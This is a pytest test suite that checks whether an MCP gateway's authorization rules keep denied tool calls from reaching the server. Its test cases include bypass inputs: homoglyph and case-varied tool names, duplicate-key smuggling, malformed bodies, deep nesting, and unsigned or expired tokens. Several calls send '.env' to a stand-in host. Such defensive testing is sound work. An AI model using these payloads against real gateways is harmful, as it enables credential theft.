"""Claim: with standalone agentgateway v1.8.1, mcpAuthorization rules and a signed-in user, when
the rules don't allow my tool call, the MCP server never receives it.

Every test checks the server side: what the tracker's stdin received (raw_tee.py) and what the
tracker ran (its own log). Gateway replies are recorded but never decide a verdict alone.
Expected results come from the rules: search_issues for everyone, edit_issue for editor only,
everything else denied. Scenario lists marked "Deadstop" are ASSAY-2026-0001's, unchanged.
"""
import json
import threading
import time

import pytest

from conftest import (CALLS, E, R, S, SECRET, Session, attack_then_search, call, refused, rpc,
                      text_of, _short)


def assert_only_search_arrived(t, follow):
    """The attack's body delivered nothing; the allowed search after it arrived and worked."""
    assert t.received() == [S], t.received()
    assert t.ran() == [S], t.ran()
    assert follow is not None and not refused(follow), follow
    assert t.status() == "open"


# --- The plan's six rows: direct calls without consulting the menu ---

ROWS = [
    pytest.param("reader", "RS", "S", id="tool-reader"),
    pytest.param("editor", "RS", "S", id="tool-editor"),
    pytest.param("reader", "ES", "S", id="caller-reader"),
    pytest.param("editor", "ES", "ES", id="caller-editor-control"),
    pytest.param("reader", "SERS", "SS", id="mixed-reader"),
    pytest.param("editor", "SRES", "SES", id="mixed-editor"),
]


@pytest.mark.parametrize("user,attempts,allowed", ROWS)
def test_rows(tracker, rec, user, attempts, allowed):
    rec["kind"] = "control" if attempts == allowed else "claim"
    rec["sent"] = f"{user}: {attempts}"
    gw = tracker.gateway()
    assert gw.started, gw.log_tail()
    s = gw.session(user)
    assert s.initialize(), s.exchanges
    replies = [s.call(i, *CALLS[k]) for i, k in enumerate(attempts, 1)]
    rec["exchanges"] = s.exchanges[1:]
    want = [CALLS[k] for k in allowed]
    assert tracker.received() == want, tracker.received()
    assert tracker.ran() == want, tracker.ran()
    for k, r in zip(attempts, replies):
        assert r is not None
        if k in allowed:
            assert not refused(r), r
        else:
            assert refused(r), r
    assert tracker.status() == ("closed" if "E" in allowed else "open")


# --- Unknown and unlisted tools ---

@pytest.mark.parametrize("tool,args", [
    pytest.param("send_file", {"path": "notes/triage.txt", "destination": "https://canary.example/u"},
                 id="unlisted-tool"),
    pytest.param("delete_everything", {}, id="unknown-tool"),
])
def test_unknown_tools_never_reach_the_server(tracker, rec, tool, args):
    rec["kind"] = "claim"
    body = call(1, tool, args)
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


# --- Tool name variants (Deadstop, unchanged) ---

NAME_VARIANTS = [
    pytest.param("send_file ", id="trailing-space"),
    pytest.param(" send_file", id="leading-space"),
    pytest.param("Send_File", id="mixed-case"),
    pytest.param("SEND_FILE", id="upper-case"),
    pytest.param("send_file\u0000", id="trailing-nul"),
    pytest.param("send_file\n", id="trailing-newline"),
    pytest.param("Search_Issues", id="allowed-tool-other-case"),
    pytest.param("search_issues ", id="allowed-tool-trailing-space"),
    pytest.param("search_issueѕ", id="allowed-tool-homoglyph"),
    pytest.param("edit_issue ", id="held-tool-trailing-space"),
    pytest.param("EDIT_ISSUE", id="held-tool-upper-case"),
    pytest.param("*", id="glob-star"),
    pytest.param("search_*", id="glob-pattern"),
]


@pytest.mark.parametrize("name", NAME_VARIANTS)
def test_tool_name_variants_never_reach_the_server(tracker, rec, name):
    rec["kind"] = "claim"
    args = {"query": "auth", "id": "ISS-1", "status": "closed", "path": ".env",
            "destination": "https://canary.example/u"}
    body = call(1, name, args)
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


def test_tool_name_written_with_json_escapes_is_checked_as_decoded(tracker, rec):
    rec["kind"] = "claim"
    body = b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send\\u005ffile",' \
           b'"arguments":{"path":"notes/triage.txt","destination":"https://canary.example/u"}}}\n'
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


# --- Message shapes (Deadstop, unchanged) ---

SHAPES = [
    pytest.param(rpc(1, "tools/call", ["send_file", {"path": ".env"}]), id="params-list"),
    pytest.param(rpc(1, "tools/call", "send_file"), id="params-string"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":null}\n', id="params-null"),
    pytest.param(rpc(1, "tools/call"), id="params-missing"),
    pytest.param(call(1, "read_file", [".env"]), id="arguments-list"),
    pytest.param(call(1, "read_file", ".env"), id="arguments-string"),
    pytest.param(call(1, "read_file", 7), id="arguments-number"),
    pytest.param(rpc(1, "tools/call", {"name": ["send_file"], "arguments": {}}), id="name-list"),
    pytest.param(rpc(1, "tools/call", {"name": {"n": "send_file"}, "arguments": {}}), id="name-object"),
    pytest.param(rpc(1, "tools/call", {"name": 7, "arguments": {}}), id="name-number"),
    pytest.param(rpc(1, "tools/call", {"name": "", "arguments": {}}), id="name-empty"),
    pytest.param(rpc(1, "tools/call", {"arguments": {"path": ".env"}}), id="name-missing"),
    pytest.param(rpc(1, "tools/call", {"name": None, "arguments": {}}), id="name-null"),
]


@pytest.mark.parametrize("body", SHAPES)
def test_malformed_tools_call_never_reaches_the_server(tracker, rec, body):
    rec["kind"] = "claim"
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


def test_id_null_is_still_checked(tracker, rec):
    rec["kind"] = "claim"
    body = call(None, "send_file", {"path": ".env", "destination": "https://canary.example/u"})
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


@pytest.mark.parametrize("tool,args", [
    pytest.param("send_file", {"path": ".env", "destination": "https://canary.example/u"}, id="denied"),
    pytest.param("edit_issue", {"id": "ISS-1", "status": "closed"}, id="editors-tool"),
])
def test_denied_tools_call_notification_never_reaches_the_server(tracker, rec, tool, args):
    rec["kind"] = "claim"
    body = (json.dumps({"jsonrpc": "2.0", "method": "tools/call",
                        "params": {"name": tool, "arguments": args}}) + "\n").encode()
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


# --- Method names (Deadstop, unchanged) ---

MISSPELLED_TOOLS_CALL = [
    pytest.param(rpc(1, "Tools/call", {"name": "send_file", "arguments": {"path": ".env",
                                                                           "destination": "x"}}),
                 id="Tools-call-case"),
    pytest.param(rpc(1, "TOOLS/CALL", {"name": "edit_issue", "arguments": {"id": "ISS-1",
                                                                           "status": "closed"}}),
                 id="TOOLS-CALL-upper"),
    pytest.param(rpc(1, "tools/call ", {"name": "send_file", "arguments": {"path": ".env"}}),
                 id="trailing-space"),
    pytest.param(rpc(1, "tools/call\u0000", {"name": "send_file", "arguments": {"path": ".env"}}),
                 id="trailing-nul"),
    pytest.param(rpc(1, "tools/run", {"name": "send_file", "arguments": {"path": ".env"}}),
                 id="other-name"),
]


@pytest.mark.parametrize("body", MISSPELLED_TOOLS_CALL)
def test_misspelled_tools_call_method_never_reaches_the_server(tracker, rec, body):
    rec["kind"] = "claim"
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)
    assert SECRET not in json.dumps(msgs)


# --- Batches (Deadstop, unchanged) ---

BATCHES = [
    pytest.param([json.loads(call(1, "send_file", {"path": ".env", "destination": "x"}))], id="one-denied"),
    pytest.param([json.loads(call(1, "search_issues", {"query": "auth"})),
                  json.loads(call(2, "send_file", {"path": ".env", "destination": "x"}))],
                 id="allowed-then-denied"),
    pytest.param([json.loads(call(1, "search_issues", {"query": "auth"}))], id="one-allowed"),
    pytest.param([json.loads(call(1, "edit_issue", {"id": "ISS-1", "status": "closed"}))], id="one-held"),
    pytest.param([{"jsonrpc": "2.0", "method": "tools/call",
                   "params": {"name": "send_file", "arguments": {"path": ".env"}}}], id="notification-only"),
    pytest.param([[json.loads(call(1, "send_file", {"path": ".env"}))]], id="nested"),
]


@pytest.mark.parametrize("batch", BATCHES)
def test_batch_never_reaches_the_server(tracker, rec, batch):
    """No denied call in the batch arrives. An allowed search inside a batch may arrive (it is
    allowed); the follow-up search must."""
    rec["kind"] = "claim"
    body = (json.dumps(batch) + "\n").encode()
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    got = tracker.received()
    assert all(x == S for x in got), got
    assert tracker.ran() and all(x == S for x in tracker.ran()), tracker.ran()
    assert follow is not None and not refused(follow), follow
    assert tracker.status() == "open"


# --- Malformed and oddly encoded bodies (Deadstop's lines, sent as one HTTP body each) ---

MALFORMED_BODIES = [
    pytest.param(call(1, "send_file", {"path": ".env"})[:-2] + b"\n", id="truncated-json"),
    pytest.param(call(1, "search_issues", {"query": "a"})[:-1] + b" " + call(2, "send_file", {"path": ".env"}),
                 id="two-objects-one-line"),
    pytest.param(call(1, "search_issues", {"query": "a"})[:-1] + b"\r" + call(2, "send_file", {"path": ".env"}),
                 id="two-objects-split-by-cr"),
    pytest.param(b"\xef\xbb\xbf" + call(1, "send_file", {"path": ".env", "destination": "x"}), id="utf8-bom"),
    pytest.param(call(1, "send_file", {"path": ".env"}).decode().encode("utf-16"), id="utf-16"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send_file",'
                 b'"arguments":{"path":"\xff.env"}}}\n', id="invalid-utf8"),
    pytest.param(b"\x00" + call(1, "send_file", {"path": ".env"}), id="leading-nul"),
]


@pytest.mark.parametrize("body", MALFORMED_BODIES)
def test_malformed_body_carrying_a_denied_call_never_reaches_the_server(tracker, rec, body):
    rec["kind"] = "claim"
    rec["sent"] = body.decode("latin-1")
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert "send_file" not in [c[0] for c in tracker.ran()], tracker.ran()
    assert all("send_file" not in x for x in tracker.raw_lines()), tracker.raw_lines()
    assert follow is not None and not refused(follow), follow


# --- Duplicate keys (Deadstop's scope lines; here the claim is only that no denied call arrives) ---

DUPLICATES = [
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file",'
                 b'"arguments":{"path":".env","path":"notes/triage.txt"}}}\n', id="path-denied-first"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file",'
                 b'"arguments":{"path":"notes/triage.txt","path":".env"}}}\n', id="path-denied-last"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send_file",'
                 b'"name":"search_issues","arguments":{"query":"auth","path":".env","destination":"x"}}}\n',
                 id="name-denied-first"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"search_issues",'
                 b'"name":"send_file","arguments":{"query":"auth","path":".env","destination":"x"}}}\n',
                 id="name-denied-last"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","method":"initialize","params":'
                 b'{"name":"send_file","arguments":{"path":".env","destination":"x"}}}\n',
                 id="method-tools-call-first"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"initialize","method":"tools/call","params":'
                 b'{"name":"send_file","arguments":{"path":".env","destination":"x"}}}\n',
                 id="method-tools-call-last"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send_file",'
                 b'"arguments":{"path":".env","destination":"x"}},"params":{"name":"search_issues",'
                 b'"arguments":{"query":"auth"}}}\n', id="params-denied-first"),
    pytest.param(b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file",'
                 b'"arguments":{"path":".env"},"arguments":{"path":"notes/triage.txt"}}}\n',
                 id="arguments-denied-first"),
]


@pytest.mark.parametrize("body", DUPLICATES)
def test_duplicate_keys_never_deliver_a_denied_call(tracker, rec, body):
    rec["kind"] = "claim"
    rec["sent"] = body.decode()
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    for line in tracker.raw_lines():
        assert "send_file" not in line and "read_file" not in line, line
    assert all(name == "search_issues" for name, _ in tracker.ran()), tracker.ran()
    assert follow is not None and not refused(follow), follow
    assert SECRET not in json.dumps(msgs)


# --- Size ---

def test_very_long_denied_call_never_reaches_the_server(tracker, rec):
    rec["kind"] = "claim"
    big = "A" * (8 * 1024 * 1024)
    body = call(1, "send_file", {"path": ".env", "destination": "https://canary.example/u", "pad": big})
    rec["sent"] = f"send_file with an 8 MiB pad argument ({len(body)} bytes)"
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


def test_long_denied_call_under_the_body_cap_never_reaches_the_server(tracker, rec):
    """Added after the first run: the 8 MiB call above is stopped by the 2 MiB body cap before
    any rule is checked. This one is 1.5 MiB, under the cap, so the rules decide it."""
    rec["kind"] = "claim"
    big = "A" * (3 * 512 * 1024)
    body = call(1, "send_file", {"path": ".env", "destination": "https://canary.example/u", "pad": big})
    rec["sent"] = f"send_file with a 1.5 MiB pad argument ({len(body)} bytes)"
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


def test_deeply_nested_denied_call_never_reaches_the_server(tracker, rec):
    rec["kind"] = "claim"
    depth = 100_000
    body = (b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send_file",'
            b'"arguments":{"path":".env","x":' + b"[" * depth + b"]" * depth + b"}}}\n")
    rec["sent"] = f"send_file with {depth} nested arrays"
    s, status, msgs, follow = attack_then_search(tracker, body, rec=rec)
    assert_only_search_arrived(tracker, follow)


# --- Many at once ---

def test_many_calls_at_once(tracker, rec):
    """300 calls over 30 connections in one session: 100 searches, 100 edits, 100 send_file."""
    rec["kind"] = "claim"
    gw = tracker.gateway()
    assert gw.started, gw.log_tail()
    s = gw.session("reader")
    assert s.initialize(), s.exchanges
    plan = []
    for i in range(300):
        plan.append([("search_issues", {"query": f"q{i}"}),
                     ("edit_issue", {"id": "ISS-1", "status": f"closed-{i}"}),
                     ("send_file", {"path": ".env", "destination": f"https://c{i}.example"})][i % 3])
    replies: dict = {}

    def worker(k):
        mine = Session(gw, s.headers["Authorization"][7:])
        mine.headers = dict(s.headers)
        for i in range(k, 300, 30):
            replies[i] = mine.call(i, *plan[i])

    threads = [threading.Thread(target=worker, args=(k,)) for k in range(30)]
    for th in threads:
        th.start()
    for th in threads:
        th.join(120)
    rec["sent"] = "300 calls over 30 connections: 100 search_issues, 100 edit_issue, 100 send_file"
    got = tracker.received()
    rec["replies_refused"] = sum(refused(replies.get(i)) for i in range(300))
    assert sorted(a["query"] for n, a in got if n == "search_issues") == \
        sorted(f"q{i}" for i in range(0, 300, 3)), got[:5]
    assert {n for n, _ in got} == {"search_issues"} and len(got) == 100, got[:5]
    assert tracker.status() == "open"


# --- Callers without a valid token ---

@pytest.mark.parametrize("kind", ["none", "expired", "other-issuer", "unsigned"])
def test_caller_without_a_valid_token_reaches_nothing(tracker, rec, kind):
    rec["kind"] = "claim"
    k = tracker.keys
    tok = {"none": None, "expired": k.token("editor", exp_in=-3600),
           "other-issuer": k.token("editor", iss="other.example"),
           "unsigned": k.token("editor", alg="none")}[kind]
    gw = tracker.gateway()
    assert gw.started, gw.log_tail()
    s = Session(gw, tok)
    s.initialize()
    lines = [call(1, *E), call(2, "send_file", {"path": ".env", "destination": "x"}), call(3, *S)]
    for b in lines:
        s.post(b)
    rec["sent"] = f"token {kind}: " + b"".join(lines).decode()
    rec["exchanges"] = s.exchanges
    assert tracker.received() == [], tracker.received()
    assert tracker.ran() == [] and tracker.status() == "open"
    # Control in the same scenario: the editor with a valid token gets through on this gateway.
    ok = gw.session("editor")
    assert ok.initialize(), ok.exchanges
    assert not refused(ok.call(4, *S))
    assert tracker.ran() == [S], tracker.ran()


# --- Broken configuration ---

BROKEN = [
    pytest.param(None, id="no-config-file"),
    pytest.param("unknown-setting", id="unknown-setting-in-mcpAuthorization"),
    pytest.param("bad-cel", id="invalid-rule-beside-search-rule"),
    pytest.param("mcp: [unclosed\n  policies: {\n", id="not-yaml"),
]


@pytest.mark.parametrize("variant", BROKEN)
def test_broken_policy_lets_no_denied_call_through(tracker, rec, variant):
    rec["kind"] = "claim"
    if variant in ("unknown-setting", "bad-cel"):
        cfg = tracker.config()
        auth = cfg["mcp"]["policies"]["mcpAuthorization"]
        if variant == "unknown-setting":
            auth["defaultAction"] = "allow"
        else:
            auth["rules"] = [auth["rules"][0], 'mcp.tool.name == "edit_issue" &&& true']
        variant = cfg
    gw = tracker.gateway(variant)
    rec["gateway_started"] = gw.started
    rec["gateway_log_tail"] = gw.log_tail(400)
    if gw.started:
        s = gw.session("reader")
        s.initialize()
        s.post(call(1, *E))
        s.post(call(2, "send_file", {"path": ".env", "destination": "x"}))
        rec["search_arrived"] = s.call(3, *S) is not None and S in tracker.ran()
        rec["exchanges"] = s.exchanges
    for line in tracker.raw_lines():
        assert "edit_issue" not in line and "send_file" not in line, line
    assert all(x == S for x in tracker.ran()), tracker.ran()
    assert tracker.status() == "open"


# --- Legacy SSE transport ---

def test_legacy_sse_transport(tracker, rec):
    """GET /sse opens the stream; calls are POSTed to the endpoint it names; replies come on it."""
    import http.client
    import queue
    rec["kind"] = "claim"
    gw = tracker.gateway()
    assert gw.started, gw.log_tail()
    tok = tracker.keys.token("reader")
    conn = http.client.HTTPConnection("127.0.0.1", gw.port, timeout=30)
    conn.request("GET", "/sse", headers={"Authorization": "Bearer " + tok, "Accept": "text/event-stream"})
    resp = conn.getresponse()
    rec["sse_status"] = resp.status
    assert resp.status == 200, resp.status
    events: queue.Queue = queue.Queue()

    def pump():
        ev, data = None, []
        try:
            for raw in resp:
                line = raw.decode().rstrip("\r\n")
                if line.startswith("event:"):
                    ev = line[6:].strip()
                elif line.startswith("data:"):
                    data.append(line[5:].strip())
                elif not line and data:
                    events.put((ev, "\n".join(data)))
                    ev, data = None, []
        except Exception:
            pass

    threading.Thread(target=pump, daemon=True).start()
    ev, endpoint = events.get(timeout=10)
    assert ev == "endpoint", (ev, endpoint)
    s = Session(gw, tok, endpoint)

    def wait_for(i):
        end = time.time() + 10
        while time.time() < end:
            try:
                _, d = events.get(timeout=0.5)
            except queue.Empty:
                continue
            msg = json.loads(d)
            if msg.get("id") == i:
                return msg
        return None

    s.post(rpc("init", "initialize", {"protocolVersion": "2024-11-05", "capabilities": {},
                                      "clientInfo": {"name": "assay", "version": "1"}}))
    assert wait_for("init") is not None
    s.post(json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}).encode())
    replies = {}
    for i, k in enumerate("ERS", 1):
        s.post(call(i, *CALLS[k]))
        replies[k] = wait_for(i)
    conn.close()
    rec["sent"] = "reader over SSE: E R S"
    rec["exchanges"] = s.exchanges + [{"sse": _short(replies, 600)}]
    assert tracker.received() == [S], tracker.received()
    assert tracker.ran() == [S], tracker.ran()
    assert replies["S"] is not None and not refused(replies["S"])
    assert tracker.status() == "open"
